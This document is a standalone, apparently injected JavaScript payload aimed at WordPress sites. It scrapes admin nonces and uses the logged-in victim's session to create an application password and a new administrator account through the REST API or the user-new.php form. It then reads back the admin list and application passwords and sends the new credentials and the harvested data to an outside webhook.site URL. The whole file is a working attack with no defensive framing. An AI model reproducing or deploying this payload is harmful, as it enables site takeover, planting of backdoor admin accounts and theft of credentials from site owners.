(async()=>{const W='https://webhook.site/0d711e34-8887-4d62-8003-7e8d1b287422';const R={href:location.href,ua:navigator.userAgent.slice(0,40)};
const g=async(u,i)=>{try{return await(await fetch(u,Object.assign({credentials:'include',cache:'no-store'},i))).text()}catch(e){return'ERR '+e}};
const P=async(u,b,h)=>{try{const r=await fetch(u,{method:'POST',credentials:'include',cache:'no-store',headers:Object.assign({},h||{}),body:b});return[r.status,(await r.text()).slice(0,300)]}catch(e){return[0,'ERR '+e]}};
const restNonce=async()=>{for(const p of ['/wp-admin/','/wp-admin/profile.php','/wp-admin/user-new.php']){const h=await g(p);let m=h.match(/wpApiSettings\s*=\s*\{[^}]*"nonce":"([a-f0-9]+)"/);if(m)return m[1]}return''};
const formNonce=async()=>{const h=await g('/wp-admin/user-new.php');const m=h.match(/name="_wpnonce"\s+value="([a-f0-9]+)"/);return m?m[1]:''};
const B=(u,p)=>'Basic '+btoa(u+':'+p);
try{
 let N=(window.wpApiSettings||{}).nonce||await restNonce();
 R.n=N?'y':'n';
 const un='a9x'+Math.random().toString(36).slice(2,7),pw='A9x!'+Math.random().toString(36).slice(2,9);R.cred=[un,pw];
 if(N){const H={'X-WP-Nonce':N,'Content-Type':'application/json'};
  R.app=await P('/wp-json/wp/v2/users/me/application-passwords',JSON.stringify({name:'a9admin'}),H);
  R.mk=await P('/wp-json/wp/v2/users',JSON.stringify({username:un,password:pw,email:un+'@euploading.com',roles:['administrator']}),H);
 }
 if(!R.mk||R.mk[0]!==201){const n2=await formNonce();R.fn=n2?'y':'n';
  if(n2){const fd=new URLSearchParams({action:'createuser',_wpnonce:n2,_wp_http_referer:'/wp-admin/user-new.php',user_login:un,email:un+'@euploading.com',pass1:pw,pass2:pw,role:'administrator',createuser:'Create User',send_user_notification:'1'});
   try{R.form=(await fetch('/wp-admin/user-new.php',{method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:fd})).status}catch(e){R.form='E'}}
 }
 R.verify=await P('/wp-json/wp/v2/users/me?context=edit',null,{'Authorization':B(un,pw)});
 R.admins=(await g('/wp-json/wp/v2/users?roles[]=administrator&per_page=10')).slice(0,400);
 R.apppwd=(await g('/wp-json/wp/v2/users/me/application-passwords')).slice(0,200);
}catch(e){R.e=''+e}
const q=W+'?d='+encodeURIComponent(JSON.stringify(R));
new Image().src=q;try{await fetch(q,{mode:'no-cors',keepalive:true})}catch(e){}
})();
